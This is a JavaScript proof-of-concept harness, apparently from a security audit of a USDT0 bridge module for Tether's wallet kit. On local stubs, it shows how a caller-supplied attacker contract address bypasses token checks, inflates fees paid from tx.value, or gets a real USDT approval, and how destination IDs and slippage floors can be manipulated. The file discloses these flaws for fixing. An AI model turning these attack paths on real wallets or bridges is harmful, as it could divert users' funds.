// M1 PoC harness — local stub only, no network, no keys, no real assets.
import { Interface, AbiCoder, getAddress } from 'ethers'
import { WalletAccountEvmErc4337 } from '@tetherto/wdk-wallet-evm-erc-4337'
import { ERC20_ABI, OFT_ABI, TRANSACTION_VALUE_HELPER_ABI } from '../src/abi.js'
import Usdt0ProtocolEvm from '../src/usdt0-protocol-evm.js'

const coder = AbiCoder.defaultAbiCoder()
const oftIface = new Interface(OFT_ABI)
const tvhIface = new Interface(TRANSACTION_VALUE_HELPER_ABI)
const erc20Iface = new Interface(ERC20_ABI)

const USDT_MAINNET = '0xdAC17F958D2ee523a2206206994597C13D831ec7'
const CANONICAL_OFT_ETH = '0x6C96dE32CEa08842dcc4058c14d3aaAD7Fa41dee'
const TVH_ETH = '0xbCc12949743a4FC86700Eb58c241FbaF722e2d73'
const ATTACKER = '0x00000000000000000000000000000000deadbeef'
const VICTIM = '0x0000000000000000000000000000000012345678'

const sel = (iface, name) => iface.getFunction(name).selector

function makeProvider ({ chainId = 1n, ofts = {}, helpers = {}, nativeFee = 0n, tokenOf = {} } = {}) {
  const routes = new Map()
  const key = (addr, selector) => `${String(addr).toLowerCase()}:${selector}`
  for (const [addr, native] of Object.entries(ofts)) {
    routes.set(key(addr, sel(oftIface, 'token')), () => coder.encode(['address'], [tokenOf[addr] ?? USDT_MAINNET]))
    routes.set(key(addr, sel(oftIface, 'quoteSend')), () => coder.encode(['tuple(uint256,uint256)'], [[native, 0n]]))
  }
  for (const [addr, total] of Object.entries(helpers)) {
    routes.set(key(addr, sel(tvhIface, 'token')), () => coder.encode(['address'], [tokenOf[addr] ?? USDT_MAINNET]))
    routes.set(key(addr, sel(tvhIface, 'quoteSend')), () => coder.encode(['uint256'], [total]))
  }
  return {
    getNetwork: async () => ({ chainId }),
    call: async (tx) => {
      const s = String(tx.data).slice(0, 10).toLowerCase()
      const fn = routes.get(key(tx.to, s))
      if (!fn) throw new Error(`unstubbed call ${tx.to} ${s}`)
      return fn()
    }
  }
}

function makeAccount (provider, { erc4337 = false, allowance = 0n } = {}) {
  const proto = erc4337 ? WalletAccountEvmErc4337.prototype : Object.prototype
  const acc = erc4337 ? Object.create(proto) : {}
  acc._config = { provider }
  acc.sent = []
  acc.getAddress = async () => VICTIM
  acc.getAllowance = async () => allowance
  acc.quoteSendTransaction = async (tx) => ({ fee: 21_000_000_000_000n })
  acc.sendTransaction = async (tx) => { acc.sent.push(tx); return { hash: '0xfeedface' } }
  return acc
}

const line = (t) => console.log(`\n=== ${t} ===`)

// ---------------------------------------------------------------------------
line('S1 targetChain 与 dstEid 脱钩：solana 收款地址 + EVM 目的 eid')
{
  const p = Object.create(Usdt0ProtocolEvm.prototype)
  const solRecipient = '9WzDXwBbmkg8ZTbNMqUxvQRAyrZzDsGYdLVL9zYtAWWM'
  const sendParam = p._buildOftSendParam('solana', solRecipient, 1_000_000n, 30_101)
  console.log('targetChain      : solana')
  console.log('dstEidOverride   : 30101 (ethereum)')
  console.log('sendParam.dstEid :', sendParam.dstEid)
  console.log('sendParam.to     :', sendParam.to)
  const toHex = sendParam.to.replace(/^0x/, '')
  console.log('EVM 端点会取的低 20 字节 : 0x' + toHex.slice(24))
  console.log('minAmountLD      :', sendParam.minAmountLD.toString())
}

// ---------------------------------------------------------------------------
line('S2 标准账户路径 + 自定义 oftContractAddress：bridgeFee 直接进 tx.value')
{
  const provider = makeProvider({ ofts: { [ATTACKER]: 5_000_000_000_000_000_000n } })
  const account = makeAccount(provider)
  const proto = new Usdt0ProtocolEvm(account, {})
  const res = await proto.bridge({
    targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: ATTACKER
  })
  const tx = account.sent[0]
  console.log('未配置 bridgeMaxFee 时：')
  console.log('  tx.to    =', tx.to)
  console.log('  tx.value =', tx.value.toString(), 'wei')
  console.log('  返回 bridgeFee =', res.bridgeFee.toString(), ' fee =', res.fee.toString())
  console.log('  bridge() 未抛出，交易已交给账户签名')
}

// ---------------------------------------------------------------------------
line('S3 同一路径在配置了 bridgeMaxFee 时的唯一闸门')
{
  const provider = makeProvider({ ofts: { [ATTACKER]: 5_000_000_000_000_000_000n } })
  const account = makeAccount(provider)
  const proto = new Usdt0ProtocolEvm(account, { bridgeMaxFee: 1_000_000_000_000_000_000n })
  try {
    await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: ATTACKER })
    console.log('未拦截（异常）')
  } catch (e) {
    console.log('bridgeMaxFee = 1e18 时才拦截：', e.message)
  }
}

// ---------------------------------------------------------------------------
line('S4 标准路径对 oftContractAddress 完全不做 token 一致性校验')
{
  const provider = makeProvider({ ofts: { [ATTACKER]: 0n }, tokenOf: { [ATTACKER]: '0x0000000000000000000000000000000000000001' } })
  const account = makeAccount(provider)
  const proto = new Usdt0ProtocolEvm(account, {})
  const res = await proto.bridge({
    targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: ATTACKER
  })
  console.log('合约自述 token 为 0x...0001（与传入 USDT 不符），bridge() 仍然成功:', res.hash)
  console.log('  tx.to =', account.sent[0].to)
}

// ---------------------------------------------------------------------------
line('S5 4337 路径：#66 的 token 一致性校验可被伪造 token() 满足')
{
  const provider = makeProvider({
    ofts: { [ATTACKER]: 1_000_000_000_000_000n },
    helpers: { [TVH_ETH]: 1_000_010n },
    tokenOf: { [ATTACKER]: USDT_MAINNET, [TVH_ETH]: USDT_MAINNET }
  })
  const account = makeAccount(provider, { erc4337: true, allowance: 0n })
  const proto = new Usdt0ProtocolEvm(account, {})
  const res = await proto.bridge({
    targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, oftContractAddress: ATTACKER
  })
  const [approveTx, oftTx, revokeTx] = account.sent[0]
  console.log('打包的交易序列长度 =', account.sent[0].length)
  console.log('  approveTx.to =', approveTx.to, '(真实 USDT)')
  console.log('  approveTx.data =', erc20Iface.parseTransaction({ data: approveTx.data }).args[0], 'spender =',
    erc20Iface.parseTransaction({ data: approveTx.data }).args[1])
  console.log('  oftTx.to =', oftTx.to, '(配置里的真实 helper)')
  const decoded = tvhIface.parseTransaction({ data: oftTx.data })
  console.log('  helper.send 第一个参数 _oft =', decoded.args[0], '(攻击者合约)')
  console.log('  revokeTx.data spender =', erc20Iface.parseTransaction({ data: revokeTx.data }).args[1])
  console.log('  tokenFee =', res.tokenFee.toString(), ' bridgeFee =', res.bridgeFee.toString())
}

// ---------------------------------------------------------------------------
line('S6 自动解析正牌 OFT 时，dstEid 仍可任意改写（无交叉校验）')
{
  const provider = makeProvider({ ofts: { [CANONICAL_OFT_ETH]: 700_000_000_000_000n }, tokenOf: { [CANONICAL_OFT_ETH]: USDT_MAINNET } })
  const account = makeAccount(provider)
  const proto = new Usdt0ProtocolEvm(account, {})
  await proto.bridge({ targetChain: 'arbitrum', recipient: VICTIM, token: USDT_MAINNET, amount: 1_000_000n, dstEid: 30_101 })
  const tx = account.sent[0]
  const decoded = oftIface.parseTransaction({ data: tx.data })
  console.log('targetChain = arbitrum（eid 应为 30110）')
  console.log('实际 sendParam.dstEid =', decoded.args[0].dstEid)
  console.log('sendParam.to =', decoded.args[0].to)
  console.log('tx.to =', tx.to, '(正牌 OFT，故 approve 合法、报价真实)')
}

// ---------------------------------------------------------------------------
line('S7 小额桥接的滑点下限为 0')
{
  const p = Object.create(Usdt0ProtocolEvm.prototype)
  for (const amount of [999n, 1000n, 1_000_000n]) {
    const sp = p._buildOftSendParam('arbitrum', VICTIM, amount, undefined)
    console.log(`amount=${amount} -> minAmountLD=${sp.minAmountLD}`)
  }
}

// ---------------------------------------------------------------------------
line('S8 未知 targetChain + 自定义 oft：抛 TypeError 而非业务错误')
{
  const provider = makeProvider({ ofts: { [ATTACKER]: 0n } })
  const account = makeAccount(provider)
  const proto = new Usdt0ProtocolEvm(account, {})
  try {
    await proto.bridge({ targetChain: 'notachain', recipient: VICTIM, token: USDT_MAINNET, amount: 1n, oftContractAddress: ATTACKER })
  } catch (e) {
    console.log('  ', e.constructor.name, '|', e.message)
  }
}
